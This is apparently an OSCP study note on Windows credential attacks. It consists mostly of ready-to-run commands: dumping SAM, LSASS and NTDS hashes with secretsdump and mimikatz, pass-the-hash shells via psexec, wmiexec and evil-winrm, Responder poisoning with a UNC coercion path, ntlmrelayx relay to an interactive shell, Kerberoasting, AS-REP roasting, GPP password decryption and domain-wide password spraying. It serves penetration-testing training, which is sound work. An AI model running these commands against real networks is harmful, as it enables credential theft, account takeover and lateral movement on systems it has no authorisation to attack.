---
tags: [oscp, password-attacks, windows, ntlm, pass-the-hash]
aliases: [NTLM, Net-NTLMv2, Pass-the-Hash, Responder]
---

# 🪟 Windows Credentials and Hashes

Back to [[00 - Password Attacks MOC]]

Windows password attacks are a core OSCP topic. The key is knowing **which kind of hash** you have — it decides whether you crack it or *reuse it directly*.

## Two hash types — do NOT confuse them

> [!abstract] NTLM vs Net-NTLMv2
> | | **NTLM hash** | **Net-NTLMv2** |
> | --- | --- | --- |
> | What | Stored password hash (SAM/LSASS/NTDS) | Challenge-response from auth over the network |
> | Looks like | `aad3b...:31d6cfe...` | `user::DOMAIN:1122...:hash:blob` |
> | Pass-the-Hash? | ✅ Yes | ❌ No |
> | Crack mode | `-m 1000` | `-m 5600` |
> | Captured via | secretsdump, mimikatz, SAM dump | Responder, SMB relay |

## Dumping stored NTLM hashes

### From SAM + SYSTEM (local accounts)
```bash
# If you have the hive files (copies or via reg save)
secretsdump.py -sam SAM -system SYSTEM LOCAL
secretsdump.py LOCAL -sam sam.save -system system.save
```

### Remotely with creds/hash (impacket)
```bash
secretsdump.py DOMAIN/user:password@10.10.10.10
secretsdump.py administrator@10.10.10.10 -hashes :<NTLM>
```

### From a DC (domain hashes — NTDS.dit)
```bash
secretsdump.py DOMAIN/user:pass@dc.ip     # DRSUAPI, dumps all domain hashes
```

Output row format:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NTLM>:::
```
The **last** hex block (after the 3rd colon) is the **NTLM hash** you crack (`-m 1000`) or pass.

## 🔑 Pass-the-Hash (PtH)

> [!tip] You often don't need the plaintext
> With an **NTLM hash** you authenticate *as if you had the password*. No cracking needed.

```bash
# SMB exec / shell
nxc smb 10.10.10.10 -u Administrator -H <NTLM>
psexec.py Administrator@10.10.10.10 -hashes :<NTLM>
wmiexec.py Administrator@10.10.10.10 -hashes :<NTLM>

# WinRM
evil-winrm -i 10.10.10.10 -u Administrator -H <NTLM>

# RDP (if Restricted Admin enabled)
xfreerdp /u:Administrator /pth:<NTLM> /v:10.10.10.10
```
> [!note] Pass the **NT** half. The `aad3b435...` part is the (empty) LM hash — the format is `-hashes LM:NT`, and `:<NTLM>` leaves LM blank.

## 🕸️ Capturing Net-NTLMv2 with Responder

Poison LLMNR/NBT-NS/MDNS to make a victim authenticate to you, capturing their Net-NTLMv2.

```bash
responder -I tun0            # listen & poison (interface = your VPN iface on exam)
```
Trigger victim auth (coerce, malicious link, UNC path in a form/file):
```
\\<your-ip>\share
```
Captured hash lands in `/usr/share/responder/logs/` and prints to screen. Crack it:
```bash
hashcat -m 5600 netntlmv2.hash rockyou.txt -r best64.rule
```

> [!warning] Net-NTLMv2 cannot be passed
> You must **crack** it to plaintext, OR **relay** it (below). PtH does not work on Net-NTLMv2.

## 🔁 SMB Relay (when you can't crack it)

Relay captured auth to another host where that user is admin (SMB signing must be **off**).
```bash
# 1. In Responder.conf set SMB = Off and HTTP = Off
# 2. Relay
ntlmrelayx.py -tf targets.txt -smb2support
ntlmrelayx.py -t 10.10.10.20 -smb2support -i      # -i = interactive shell
```

## 🧰 Mimikatz (on a Windows foothold)

```
privilege::debug
sekurlsa::logonpasswords     # dump creds from LSASS (NTLM + sometimes plaintext)
lsadump::sam                 # local SAM hashes
sekurlsa::pth /user:Administrator /domain:CORP /ntlm:<hash> /run:cmd.exe
```

## AD-specific credential attacks (preview)

These belong to the AD module but rely on cracking — note the flow:
- **Kerberoasting** → request TGS for an SPN account, crack offline (`-m 13100`).
  ```bash
  GetUserSPNs.py DOMAIN/user:pass -dc-ip <dc> -request
  hashcat -m 13100 tgs.hash rockyou.txt
  ```
- **AS-REP Roasting** → users with "no preauth", crack offline (`-m 18200`).
  ```bash
  GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip <dc>
  hashcat -m 18200 asrep.hash rockyou.txt
  ```

## GPP cpassword (easy domain win)

Group Policy Preferences passwords are AES-encrypted with a **public MS key** → instantly decryptable.
```bash
# Found in SYSVOL Groups.xml
gpp-decrypt <cpassword_string>
```

> [!tip] Credential reuse across the domain
> A cracked/dumped hash or password should be sprayed everywhere: `nxc smb <subnet> -u user -p pass --continue-on-success`. See [[99 - Password Attacks Playbook]].

Related: offline cracking syntax → [[04 - Cracking with Hashcat and John]].
